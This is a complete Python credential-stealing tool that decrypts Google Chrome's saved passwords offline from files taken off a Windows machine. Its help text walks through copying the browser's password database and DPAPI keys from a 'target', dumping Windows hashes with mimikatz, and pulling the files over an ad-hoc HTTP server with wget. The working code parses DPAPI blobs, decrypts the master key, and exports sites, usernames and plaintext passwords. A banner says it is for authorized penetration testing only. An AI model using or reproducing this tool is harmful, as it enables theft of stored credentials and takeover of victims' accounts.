#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
chrome-login-decrypt.py
=======================
Decrypt Chrome saved passwords offline on Linux / Kali.

Part of:  https://github.com/mohanmg04/browser-data-extractor

Files to copy from the Windows machine
----------------------------------------
  1. Login Data
       %LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data

  2. Local State
       %LOCALAPPDATA%\\Google\\Chrome\\User Data\\Local State

  3. DPAPI MasterKey folder  (for v10 blobs)
       %APPDATA%\\Microsoft\\Protect\\<SID>\\   (copy the whole folder)

  4. Windows password or NT hash of the user
       (mimikatz: sekurlsa::logonpasswords  or  lsadump::sam)

  [OPTIONAL - if the master key is already extracted]
  Use chrome-masterkey-extractor.ps1 on Windows, or mimikatz:
       sekurlsa::dpapi    ->  shows the master key in hex
       dpapi::chrome      ->  direct decryption on the machine

Requirements
------------
  pip install cryptography
  pip install impacket          (for DPAPI decryption)
  apt  install python3-impacket (alternative)

Usage examples
--------------
  # Mode 1: DPAPI offline (masterkey dir + password)
  python chrome-login-decrypt.py \\
      --LoginData  /tmp/win/Login\\ Data \\
      --LocalState /tmp/win/Local\\ State \\
      --MasterKeyDir /tmp/win/Protect/S-1-5-21-xxx-1001/ \\
      --SID S-1-5-21-xxx-1001 \\
      --Password "Winter2024!"

  # Mode 2: NT hash instead of password
  python chrome-login-decrypt.py \\
      --LoginData  /tmp/win/Login\\ Data \\
      --LocalState /tmp/win/Local\\ State \\
      --MasterKeyDir /tmp/win/Protect/S-1-5-21-xxx-1001/ \\
      --SID S-1-5-21-xxx-1001 \\
      --NTHash 31d6cfe0d16ae931b73c59d7e0c089c0

  # Mode 3: Raw AES master key (extracted on Windows)
  python chrome-login-decrypt.py \\
      --LoginData  /tmp/win/Login\\ Data \\
      --RawMasterKey 7a3f9c2e1b8d4f6a...  (64 hex chars)

  # Mode 4: Collection only (URLs + usernames, no decryption)
  python chrome-login-decrypt.py \\
      --LoginData /tmp/win/Login\\ Data \\
      --CollectOnly

  # --help-copy  ->  Show which files to copy from Windows
"""

import os, sys, gc, json, time, shutil, sqlite3, struct, argparse, tempfile
import uuid, hashlib
from base64 import b64decode
from pathlib import Path

# -- Dependency check ---------------------------------------------------------
try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except ImportError:
    sys.exit("[-] pip install cryptography")

# =============================================================================
# ANSI colours - backslash-033 is ESC (ASCII 27) which gives real terminal colour
# =============================================================================
class C:
    GRN = "\033[92m"
    RED = "\033[91m"
    CYN = "\033[96m"
    YEL = "\033[93m"
    MAG = "\033[95m"
    DIM = "\033[2m"
    BLD = "\033[1m"
    RST = "\033[0m"

    @staticmethod
    def ok(s):   return f"{C.GRN}[+]{C.RST} {s}"
    @staticmethod
    def err(s):  return f"{C.RED}[-]{C.RST} {s}"
    @staticmethod
    def info(s): return f"{C.CYN}[*]{C.RST} {s}"
    @staticmethod
    def warn(s): return f"{C.YEL}[!]{C.RST} {s}"
    @staticmethod
    def head(s): return f"{C.MAG}{C.BLD}{s}{C.RST}"

_V = False
def _log(m):    _V and print(C.info(m))
def _hex(l, d): _V and d and print(C.info(f"{l}: {d.hex().upper()}"))

# =============================================================================
# Instruction helper
# =============================================================================
COPY_INSTRUCTIONS = f"""
{C.BLD}{C.CYN}Files to copy from the Windows machine{C.RST}
{'-'*50}

{C.BLD}Step 1: Copy Chrome files{C.RST}

  PowerShell (run on the target Windows machine):
  {C.DIM}
  $dest = "C:\\Temp\\chrome_dump"
  New-Item -ItemType Directory -Force $dest | Out-Null

  # Login Data (SQLite DB with encrypted passwords)
  Copy-Item "$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data" $dest

  # Local State (has the encrypted AES master key)
  Copy-Item "$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Local State" $dest
  {C.RST}

{C.BLD}Step 2: Copy DPAPI MasterKey files{C.RST}
  {C.DIM}
  # Get current user SID
  $sid = [System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value
  Write-Host "SID: $sid"

  # Copy masterkey folder
  $mkdir = "$env:APPDATA\\Microsoft\\Protect\\$sid"
  Copy-Item -Recurse $mkdir "$dest\\Protect\\$sid"
  {C.RST}

{C.BLD}Step 3: Transfer to Kali Linux{C.RST}
  {C.DIM}
  # Windows side:
  python -m http.server 8888 --directory C:\\Temp\\chrome_dump

  # Kali side:
  wget -r -np http://<TARGET_IP>:8888/ -P /tmp/win_chrome/
  {C.RST}

{C.BLD}Step 4: Password options{C.RST}

  Option A: Windows password (if known):
    --Password "YourPassword"

  Option B: NT hash (from mimikatz):
    mimikatz# sekurlsa::logonpasswords
    mimikatz# lsadump::sam
    -> use --NTHash <32-char-hex>

  Option C: Chrome AES key directly (mimikatz dpapi):
    mimikatz# sekurlsa::dpapi
    -> use --RawMasterKey <64-char-hex>

{C.BLD}Step 5: Decrypt with this script{C.RST}
  {C.DIM}
  python chrome-login-decrypt.py \\
      --LoginData  /tmp/win_chrome/Login\\ Data \\
      --LocalState /tmp/win_chrome/Local\\ State \\
      --MasterKeyDir /tmp/win_chrome/Protect/S-1-5-21-...-1001/ \\
      --SID S-1-5-21-...-1001 \\
      --Password "YourPassword" \\
      --Output creds.json
  {C.RST}
"""

# =============================================================================
# DPAPI blob parser
# =============================================================================
def parse_dpapi_blob(data: bytes) -> dict:
    off = 0
    version    = struct.unpack_from("<I", data, off)[0]; off += 4
    provider   = uuid.UUID(bytes_le=data[off:off+16]);   off += 16
    mk_version = struct.unpack_from("<I", data, off)[0]; off += 4
    mk_guid    = uuid.UUID(bytes_le=data[off:off+16]);   off += 16
    flags      = struct.unpack_from("<I", data, off)[0]; off += 4
    desc_len   = struct.unpack_from("<I", data, off)[0]; off += 4
    off += desc_len
    alg_id     = struct.unpack_from("<I", data, off)[0]; off += 4
    alg_hmac   = struct.unpack_from("<I", data, off)[0]; off += 4
    salt_len   = struct.unpack_from("<I", data, off)[0]; off += 4
    salt       = data[off:off+salt_len];                  off += salt_len
    hmac_len   = struct.unpack_from("<I", data, off)[0]; off += 4
    off += hmac_len
    ct_len     = struct.unpack_from("<I", data, off)[0]; off += 4
    ciphertext = data[off:off+ct_len]
    return {
        "Version":    version,
        "Provider":   str(provider),
        "MKVersion":  mk_version,
        "GUID":       str(mk_guid).upper(),
        "Flags":      flags,
        "AlgId":      alg_id,
        "AlgIdHmac":  alg_hmac,
        "Salt":       salt,
        "Ciphertext": ciphertext,
    }

# =============================================================================
# DPAPI offline decryption via impacket
# =============================================================================
def _check_impacket() -> bool:
    try:
        import impacket.dpapi  # noqa
        return True
    except ImportError:
        return False

def decrypt_dpapi_with_impacket(blob_bytes, mk_dir, sid,
                                 password=None, nt_hash=None) -> bytes:
    from impacket.dpapi import MasterKeyFile, DPAPI_BLOB, MasterKey

    parsed = parse_dpapi_blob(blob_bytes)
    guid   = parsed["GUID"]
    _log(f"DPAPI blob GUID: {guid}")

    mk_file = None
    for fname in os.listdir(mk_dir):
        if fname.upper() == guid.upper():
            mk_file = os.path.join(mk_dir, fname); break
    if not mk_file:
        for root, dirs, files in os.walk(mk_dir):
            for f in files:
                if f.upper() == guid.upper():
                    mk_file = os.path.join(root, f); break
            if mk_file: break
    if not mk_file:
        raise FileNotFoundError(
            f"MasterKey file '{guid}' not found in '{mk_dir}'\n"
            f"  Make sure you copied %APPDATA%\\Microsoft\\Protect\\{sid}\\ fully."
        )

    _log(f"MasterKey file: {mk_file}")
    with open(mk_file, "rb") as f:
        mkf_data = f.read()

    mkf = MasterKeyFile(mkf_data)
    mk  = mkf["MasterKey"]
    decrypted_mk = None

    if password is not None:
        _log("Decrypting MasterKey with password...")
        try:   decrypted_mk = mk.decrypt(password.encode("utf-16le"), sid)
        except Exception as e: _log(f"Password decrypt failed: {e}")

    if decrypted_mk is None and nt_hash is not None:
        _log("Decrypting MasterKey with NT hash...")
        try:
            hash_bytes   = bytes.fromhex(nt_hash.replace(":", "").replace(" ", ""))
            decrypted_mk = mk.decrypt(hash_bytes, sid)
        except Exception as e: _log(f"NTHash decrypt failed: {e}")

    if not decrypted_mk:
        raise ValueError(
            "MasterKey decryption failed.\n"
            "  Check: --Password / --NTHash and --SID are correct?"
        )

    _hex("Decrypted MasterKey", decrypted_mk)
    blob = DPAPI_BLOB(blob_bytes)
    blob.decrypt(decrypted_mk)
    if not hasattr(blob, "cleartext") or blob.cleartext is None:
        raise ValueError("DPAPI blob decryption returned empty data.")
    return blob.cleartext


def decrypt_dpapi_manual(blob_bytes, mk_dir, sid,
                          password=None, nt_hash=None) -> bytes:
    parsed = parse_dpapi_blob(blob_bytes)
    guid   = parsed["GUID"]
    _log(f"DPAPI blob GUID (manual): {guid}")
    mk_file = None
    for root, _, files in os.walk(mk_dir):
        for f in files:
            if f.upper() == guid.upper():
                mk_file = os.path.join(root, f); break
        if mk_file: break
    if not mk_file:
        raise FileNotFoundError(f"MasterKey '{guid}' not found in '{mk_dir}'")

    def sha1(d): return hashlib.sha1(d).digest()
    if password is not None:
        pwd_utf16 = password.encode("utf-16le")
        sid_utf16 = (sid + "\x00").encode("utf-16le")
        prekey    = sha1(sha1(pwd_utf16) + sid_utf16)
    elif nt_hash is not None:
        hash_bytes = bytes.fromhex(nt_hash.replace(":", ""))
        sid_utf16  = (sid + "\x00").encode("utf-16le")
        prekey     = sha1(hash_bytes + sid_utf16)
    else:
        raise ValueError("Either --Password or --NTHash required")

    _log("Manual MasterKey derivation attempted (limited support)")
    raise NotImplementedError(
        "Manual DPAPI decryption has limited support.\n"
        "  Install impacket for reliable decryption:\n"
        "    pip install impacket\n"
        "    apt install python3-impacket"
    )


def decrypt_dpapi_blob(blob_bytes, mk_dir, sid, password=None, nt_hash=None) -> bytes:
    if _check_impacket():
        _log("Using impacket for DPAPI decryption")
        return decrypt_dpapi_with_impacket(blob_bytes, mk_dir, sid, password, nt_hash)
    else:
        print(C.warn("impacket not found - trying manual decryption (limited)"))
        print(C.warn("For best results: pip install impacket"))
        return decrypt_dpapi_manual(blob_bytes, mk_dir, sid, password, nt_hash)


# =============================================================================
# Chrome master key extraction
# =============================================================================
def get_master_key_from_localstate(local_state_path, mk_dir, sid, password, nt_hash) -> bytes:
    with open(local_state_path, "r", encoding="utf-8") as f:
        ls = json.load(f)
    os_crypt = ls.get("os_crypt", {})

    if "app_bound_encrypted_key" in os_crypt:
        print(C.warn("v20 (App-Bound Encryption) detected in Local State."))
        print(C.warn("v20 blobs require NCrypt key stored on the Windows host."))
        print(C.warn("v20 offline decryption is NOT possible with this tool."))
        print(C.warn("Options:"))
        print(C.warn("  1. Run chrome-masterkey-extractor.ps1 on the Windows machine"))
        print(C.warn("  2. Use --RawMasterKey if you extracted it from Chrome memory"))

    enc_key_b64 = os_crypt.get("encrypted_key")
    if not enc_key_b64:
        raise ValueError("No 'encrypted_key' found in Local State os_crypt")

    enc_key = b64decode(enc_key_b64)
    if enc_key[:5] == b"DPAPI":
        enc_key = enc_key[5:]

    _log(f"Encrypted key: {len(enc_key)} bytes")

    if mk_dir is None or sid is None:
        raise ValueError(
            "v10 DPAPI decryption requires --MasterKeyDir and --SID.\n"
            "  OR use --RawMasterKey if you already have it."
        )

    print(C.info("Decrypting Chrome master key via DPAPI..."))
    master_key = decrypt_dpapi_blob(enc_key, mk_dir, sid, password, nt_hash)
    _hex("Master key", master_key)
    return master_key


# =============================================================================
# SQLite reader
# =============================================================================
def read_login_data(login_data_path: str) -> list[dict]:
    if not os.path.isfile(login_data_path):
        print(C.err(f"Login Data not found: {login_data_path}")); return []

    tmp = os.path.join(tempfile.gettempdir(), f"offline_{os.urandom(4).hex()}.db")
    try:    shutil.copy2(login_data_path, tmp)
    except Exception as e:
        print(C.err(f"Copy failed: {e}")); return []

    rows = []
    try:
        con = sqlite3.connect(f"file:{tmp}?mode=ro", uri=True)
        con.row_factory = sqlite3.Row
        for row in con.execute(
                "SELECT signon_realm, origin_url, username_value, password_value FROM logins"):
            url  = row["signon_realm"] or row["origin_url"] or ""
            user = row["username_value"] or ""
            raw  = bytes(row["password_value"] or b"")
            if not url: continue
            h3 = raw[:3] if len(raw) >= 3 else b""
            h5 = raw[:5] if len(raw) >= 5 else b""
            if   h5 == b"DPAPI": bt = "DPAPI (legacy)"
            elif h3 == b"v10":   bt = "v10 (DPAPI)"
            elif h3 == b"v20":   bt = "v20 (ABE)"
            else:                bt = "?"
            rows.append(dict(URL=url, Username=user, BlobType=bt, Raw=raw))
        con.close()
        _log(f"Read {len(rows)} rows from Login Data")
    except Exception as e:
        print(C.err(f"SQLite error: {e}"))
    finally:
        gc.collect()
        try: os.remove(tmp)
        except: pass
    return rows


# =============================================================================
# Password decryption (AES-256-GCM)
# =============================================================================
def decrypt_password(raw: bytes, master_key: bytes) -> str | None:
    NONCE = 12; TAG = 16
    if len(raw) < 3 + NONCE + TAG: return None
    if raw[:3] not in (b"v10", b"v20"): return None
    body  = raw[3:]
    nonce = body[:NONCE]; ct = body[NONCE:-TAG]; tag = body[-TAG:]
    try:
        return AESGCM(master_key).decrypt(nonce, ct + tag, None).decode("utf-8", "replace")
    except Exception:
        return None


# =============================================================================
# Output helpers
# =============================================================================
def print_table(rows: list[dict]) -> None:
    if not rows: return
    cols   = ["Target", "Username", "Password"]
    widths = {c: len(c) for c in cols}
    for r in rows:
        for c in cols: widths[c] = max(widths[c], len(str(r.get(c, ""))))
    sep = "  "
    print(f"\n{C.head('  -- PASSWORDS --')}\n")
    print(f"{C.BLD}{sep.join(f'{c:<{widths[c]}}' for c in cols)}{C.RST}")
    print(C.DIM + sep.join("-" * widths[c] for c in cols) + C.RST)
    for r in rows:
        print(sep.join(f"{str(r.get(c,'')):<{widths[c]}}" for c in cols))
    print()

def print_collection_table(rows: list[dict]) -> None:
    if not rows: return
    cols   = ["BlobType", "Target", "Username"]
    widths = {c: len(c) for c in cols}
    for r in rows:
        for c in cols: widths[c] = max(widths[c], len(str(r.get(c, ""))))
    sep = "  "
    print(f"\n{C.head('  -- COLLECTED --')}\n")
    print(f"{C.BLD}{sep.join(f'{c:<{widths[c]}}' for c in cols)}{C.RST}")
    print(C.DIM + sep.join("-" * widths[c] for c in cols) + C.RST)
    for r in rows:
        print(sep.join(f"{str(r.get(c,'')):<{widths[c]}}" for c in cols))
    print()

def print_summary(total: int, failed: int, skipped: int) -> None:
    print(f"\n{C.head('  -- SUMMARY --')}\n")
    print(f"  {'Decrypted':<12}: {C.GRN}{total}{C.RST}")
    print(f"  {'Failed':<12}: {failed}")
    print(f"  {'Skipped v20':<12}: {skipped}\n")

def save_output(rows: list[dict], path: str) -> None:
    import csv
    keys = ["Target", "Username", "Password"]
    ext  = os.path.splitext(path)[1].lower()
    if ext == ".json":
        with open(path, "w", encoding="utf-8") as f:
            json.dump([{k: r.get(k, "") for k in keys} for r in rows], f, indent=2)
    elif ext == ".csv":
        with open(path, "w", newline="", encoding="utf-8") as f:
            w = csv.DictWriter(f, fieldnames=keys, extrasaction="ignore")
            w.writeheader(); w.writerows(rows)
    else:
        with open(path, "w", encoding="utf-8") as f:
            for r in rows:
                f.write(f"{r.get('Target','')} | {r.get('Username','')} | "
                        f"{r.get('Password','')}\n")
    print(C.ok(f"Saved {len(rows)} record(s) -> {path}"))


# =============================================================================
# Banner  (same style as chrome_xtract_win.py)
# =============================================================================
BANNER = f"""
{C.CYN}   _____ _                              _  __  ___           __
  / ___/| |_  _ __ ___   _ __ ___  ___| |/ /_/ _ \\ __  __ / /_
 | |    | ' \\| '__/ _ \\ | '_ ` _ \\/ _ \\ | '__/ /_\\ \\\\ \\/ // __|
 | |___ | | || | | (_) || | | | | |  __/ | |  |  _  | >  < \\__ \\
  \\____||_|_||_|  \\___/ |_| |_| |_|\\___|_|_|  |_| |_|/_/\\_\\ ___/{C.RST}

  {C.DIM}Offline Decryptor  |  github.com/mohanmg04/browser-data-extractor{C.RST}
  {C.YEL}Authorized penetration testing only.{C.RST}
"""


# =============================================================================
# Main
# =============================================================================
def run(args: argparse.Namespace) -> None:
    global _V; _V = args.verbose

    if args.help_copy:
        print(COPY_INSTRUCTIONS); return

    if not args.login_data:
        print(C.err("--LoginData required. Use --help-copy for instructions.")); return

    if not args.hide_banner: print(BANNER)

    print(C.info(f"Reading Login Data: {args.login_data}"))
    rows = read_login_data(args.login_data)
    if not rows: return

    print(C.info(f"Total entries: {len(rows)}"))

    from collections import Counter
    blob_counts = Counter(r["BlobType"] for r in rows)
    for bt, cnt in blob_counts.items():
        print(C.info(f"  {bt:<20}: {cnt}"))

    if args.collect_only:
        print(C.ok("Collection mode - URLs and usernames only:"))
        print_collection_table(rows)
        if args.output:
            save_output([{**r, "Password": "<encrypted>"} for r in rows], args.output)
        return

    master_key: bytes | None = None

    if args.raw_master_key:
        raw = args.raw_master_key.replace(" ", "").replace(":", "")
        try:
            master_key = bytes.fromhex(raw)
            print(C.ok(f"Using raw master key ({len(master_key)} bytes)"))
            _hex("Master key", master_key)
        except ValueError:
            print(C.err("--RawMasterKey must be hex (64 chars)")); return

    elif args.local_state:
        if not os.path.isfile(args.local_state):
            print(C.err(f"Local State not found: {args.local_state}")); return
        try:
            master_key = get_master_key_from_localstate(
                args.local_state, args.master_key_dir,
                args.sid, args.password, args.nt_hash,
            )
            print(C.ok("Master key decrypted successfully"))
        except (NotImplementedError, FileNotFoundError, ValueError) as e:
            print(C.err(str(e))); return
        except Exception as e:
            print(C.err(f"Master key error: {e}")); return

    else:
        print(C.err("Provide one of:"))
        print(C.err("  --LocalState + --MasterKeyDir + --SID + (--Password or --NTHash)"))
        print(C.err("  --RawMasterKey <hex>"))
        print(C.err("  --CollectOnly"))
        return

    if not master_key:
        print(C.err("No master key available.")); return

    results = []; failed = 0; skipped_v20 = 0
    allow_v20 = bool(args.raw_master_key)

    for row in rows:
        if row["BlobType"] == "v20 (ABE)":
            if not allow_v20:
                skipped_v20 += 1; continue
        pw = decrypt_password(row["Raw"], master_key)
        if pw is None:
            failed += 1; continue
        results.append(dict(Target=row["URL"], Username=row["Username"], Password=pw))

    print_summary(len(results), failed, skipped_v20)

    if skipped_v20 > 0:
        print(C.warn(f"{skipped_v20} v20 blobs skipped - offline decryption not possible."))
        print(C.warn("Run chrome-masterkey-extractor.ps1 on the Windows host for v20."))

    if results:
        print_table(sorted(results, key=lambda r: r["Target"]))
        if args.output:
            save_output(results, args.output)
    else:
        print(C.warn("No credentials decrypted."))
        print(C.warn("Check: wrong password, wrong SID, or wrong MasterKey GUID?"))


# =============================================================================
# CLI
# =============================================================================
if __name__ == "__main__":
    ap = argparse.ArgumentParser(
        prog="chrome-login-decrypt.py",
        description="Decrypt Windows Chrome credentials offline on Linux/Kali "
                    "(mohanmg04/browser-data-extractor)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Tip: use --help-copy to see which files to grab from Windows"
    )
    ap.add_argument("--LoginData",    dest="login_data",     metavar="PATH",
                    help="Path to copied 'Login Data' file")
    ap.add_argument("--LocalState",   dest="local_state",    metavar="PATH",
                    help="Path to copied 'Local State' file")
    ap.add_argument("--MasterKeyDir", dest="master_key_dir", metavar="DIR",
                    help="Path to copied %%APPDATA%%\\Microsoft\\Protect\\<SID>\\ folder")
    ap.add_argument("--SID",          dest="sid",            metavar="SID",
                    help="Windows user SID (e.g. S-1-5-21-...-1001)")
    ap.add_argument("--Password",     dest="password",       metavar="PASS",
                    help="Windows user password")
    ap.add_argument("--NTHash",       dest="nt_hash",        metavar="HASH",
                    help="NT hash of user password (32 hex chars)")
    ap.add_argument("--RawMasterKey", dest="raw_master_key", metavar="HEX",
                    help="Raw AES master key in hex (from chrome-masterkey-extractor.ps1)")
    ap.add_argument("--CollectOnly",  dest="collect_only",   action="store_true",
                    help="Only show URLs + usernames, no decryption")
    ap.add_argument("--HideBanner",   dest="hide_banner",    action="store_true")
    ap.add_argument("--Verbose",      dest="verbose",        action="store_true")
    ap.add_argument("--Output",       dest="output",         metavar="FILE",
                    help="Save results to .json / .csv / .txt")
    ap.add_argument("--help-copy",    dest="help_copy",      action="store_true",
                    help="Show step-by-step: which files to copy from Windows")

    args = ap.parse_args()
    run(args)
